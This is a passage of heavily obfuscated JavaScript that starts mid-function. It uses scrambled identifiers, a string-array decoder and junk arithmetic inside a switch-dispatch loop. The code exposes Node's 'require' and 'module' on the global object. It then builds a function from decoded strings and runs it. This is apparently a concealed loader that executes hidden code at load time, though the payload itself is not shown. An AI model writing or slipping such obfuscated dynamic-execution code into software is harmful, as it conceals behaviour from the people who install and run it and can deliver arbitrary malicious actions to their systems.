WRJ_CQhLR=cXCTx_zSOTFa_nB[Number(-0x25f0)+0x1738+0xeb8],DQBMHiGOCPEIRHQO=zLo$Tv_V+WRJ_CQhLR,wfsxh$ho=sEVMwdCukLECUDZcoKKf[DQBMHiGOCPEIRHQO];return!wfsxh$ho?(iSWeW$fhv['ZxIIpP']===undefined&&(iSWeW$fhv['ZxIIpP']=!![]),aC_DfrKy_HvqJc=iSWeW$fhv['oDmbQR'](aC_DfrKy_HvqJc),sEVMwdCukLECUDZcoKKf[DQBMHiGOCPEIRHQO]=aC_DfrKy_HvqJc):aC_DfrKy_HvqJc=wfsxh$ho,aC_DfrKy_HvqJc;},iSWeW$fhv(sEVMwdCukLECUDZcoKKf,TfHqysq$frQc);}!function(pafQNAVhqtjEUNwpuH,kh_EDbfPdNsC_kp){var lUQsFmX_vcsWB_xfsEfI=iSWeW$fhv,RPXtx_RLI_xZywplOZudouY={'ohgOs':lUQsFmX_vcsWB_xfsEfI(0xc4),'eklii':lUQsFmX_vcsWB_xfsEfI(0xce),'JyXha':function(L_VrEyVAmwCMYAMlzqyavshl_R,rxagwHeKSYfpelTHcdZuzFHkV,ZKSyhOgo$WF_ZyhGBaXR){return L_VrEyVAmwCMYAMlzqyavshl_R(rxagwHeKSYfpelTHcdZuzFHkV,ZKSyhOgo$WF_ZyhGBaXR);},'fLbMJ':lUQsFmX_vcsWB_xfsEfI(0xb8),'lvsoX':function(Ues_yPsWAyWxHSkWgWOmPIlnwU,Plt$UbrBmF){return Ues_yPsWAyWxHSkWgWOmPIlnwU(Plt$UbrBmF);},'esmEL':lUQsFmX_vcsWB_xfsEfI(0xcd),'qZQaB':function(iQxnj_Sr_CUzyhG,hHbzuVitJPRFAAI){return iQxnj_Sr_CUzyhG===hHbzuVitJPRFAAI;},'cqaXg':lUQsFmX_vcsWB_xfsEfI(0xaf)},QstRcFPHplSGOYpxLbEZMMvmr=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xbd)][lUQsFmX_vcsWB_xfsEfI(0xb4)]('|'),CIjCVAJPNJcGjJF_nNGDYBC=parseInt(0x12d3)+parseInt(0x14b)+Math.trunc(-parseInt(0x141e));while(!![]){switch(QstRcFPHplSGOYpxLbEZMMvmr[CIjCVAJPNJcGjJF_nNGDYBC++]){case'0':var QNzLaZhNyZBlNljLlH=peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc6)]),WriZrjhxFGjtbPSreLAG_h$u=peel[QNzLaZhNyZBlNljLlH[lUQsFmX_vcsWB_xfsEfI(0xba)](parseInt(-parseInt(0x1cb7))*Math.trunc(-0x1)+-parseInt(0x98a)+parseInt(-parseInt(0x1))*Math.max(parseInt(0x132d),0x132d),-parseInt(0x3d)*0x6b+parseInt(0x6da)+parseInt(0x12b0)*0x1)],asav_n=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb1)](WriZrjhxFGjtbPSreLAG_h$u,'',peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb6)]));continue;case'1':pafQNAVhqtjEUNwpuH['z']=z;continue;case'2':RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb1)](WriZrjhxFGjtbPSreLAG_h$u,'',RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc3)](asav_n,peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xbb)])))(Math.max(-0x1d6,-parseInt(0x1d6))*0x3+-parseInt(0x263c)+-0x9*Math.floor(-0x5f3));continue;case'3':pafQNAVhqtjEUNwpuH[oFTjev[0x202a+Math.trunc(-parseInt(0x959))*Math.max(-0x3,-0x3)+-parseInt(0x3c35)]]=kh_EDbfPdNsC_kp,RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc5)](typeof module,oFTjev[parseFloat(-0xdf)*-0x23+0x2*parseInt(0x1257)+-0x432a])&&(pafQNAVhqtjEUNwpuH[oFTjev[0x15d9*-0x1+Math.floor(-parseInt(0x1a4b))+0x1813*0x2]]=module);continue;case'4':var oFTjev=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc3)](splitLane,RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb3)]);continue;}break;}}(global,require);
